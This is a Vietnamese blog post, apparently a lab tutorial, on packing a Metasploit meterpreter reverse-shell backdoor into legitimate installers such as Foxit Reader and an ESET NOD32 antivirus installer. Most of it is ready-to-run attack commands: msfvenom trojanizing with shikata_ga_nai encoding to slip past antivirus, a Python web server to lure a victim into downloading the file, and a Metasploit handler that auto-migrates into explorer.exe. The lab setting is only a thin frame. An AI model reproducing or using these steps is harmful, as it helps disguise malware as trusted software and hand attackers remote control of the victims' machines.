---
title: "LAB EC3 - Đóng gói Virus vào trong Software Hợp Pháp để tạo kết nối vĩnh viễn"
date: 2021-06-15
categories: 
  - "legal-hacking"
---

14 Tháng Sáu 2021

2:27 CH

Cài cấm mã độc vào file applications chính hãng.

msfvenom --help

Đầu tiên download file trên chính hãng ví dụ là Foxit\_reder.

msfvenom -p windows/meterpreter/reverse\_tcp LHOST=10.0.2.15 LPORT=1115 --platform windows -a x86 -f exe -x /root/Desktop/khoa/Foxit\_reder.exe -k -o /root/Desktop/khoa/Foxit\_reder.exe

Kiểm tra:

file /root/Desktop/khoa/Foxit\_reder.exe

chạy python3 server để lấy link:

cd/Desktop/khoa

python3 -m http.server 8000

Tạo handler

msfconsole -q

use exploit/multi/handler

set payload windows/x64/meterpreter/reverse\_tcp

set LHOST 10.0.2.15

set LPORT 1115

Set thêm auto run Script để tự động khởi chạy shell

 set AutoRunScript 'post/windows/manage/migrate NAME=explorer.exe SPAWN=false'

exploit

Trong bài lab này chúng ta tạo backdoor đóng gói vào file applications, cục thể chúng ta đóng gói chung với phần mềm antivius eset\_nod32.exe luôn nhe. Nghe có vẽ ngon nhỉ.

B1: Đầu tiên chúng ta download file antivirus về.

![](images/image-18.png)

![](images/image-19.png)

Chúng ta lưu chúng ở Desktop thư mục khoa nhe.

B2: Mở terminal lên chạy shell tạo backdoor và mã hóa backdoor luôn để có thể qua mặc được antivirus.

┌──(root💀kali)-\[~\]

└─# msfvenom -p windows/meterpreter/reverse\_tcp LHOST=10.0.2.15 LPORT=1111 --platform windows -a x86 -f exe -o /root/Desktop/khoa/eset\_nod32.exe -e x86/shikata\_ga\_nai -i 4 -k -x /root/Desktop/khoa/eset\_nod32\_antivirus\_live\_installer.exe

![](images/image-20.png)

File đã tạo xong chúng ta kiểm tra lại nhé:

\# file /root/Desktop/khoa/eset\_nod32.exe    

![](images/image-21.png)

Tiếp theo chúng ta tạo web python để dụ nạn nhân vào.

\# cd /root/Desktop/khoa

┌──(root💀kali)-\[~/Desktop/khoa\] └─# python3 -m http.server 8081

![](images/image-22.png)

Đã tạo xong web python3.

Tiếp theo tạo kênh lắng nghe handler, mở một terminal mới

\# msfdb init  

\# msfconsole -q

msf6 > use exploit/multi/handler msf6 exploit(multi/handler) > options

![](images/image-23.png)

Set các điều kiện cần:

msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse\_tcp

payload => windows/meterpreter/reverse\_tcp

msf6 exploit(multi/handler) > set LPORT 1111

msf6 exploit(multi/handler) > set LHOST 10.0.2.15

![](images/image-24.png)

![](images/image-25.png)

msf6 exploit(multi/handler) > exploit

![](images/image-26.png)

Kênh lắng nghe đã được bật. Trên máy meta3 mở trình vào link download file antivirus về cài đặt nhé:

![](images/image-27.png)

![](images/image-28.png)

![](images/image-29.png)

Các kỹ thuật encoder hết sức nguy hiểm chúng ta cần đề phòng application nhé.
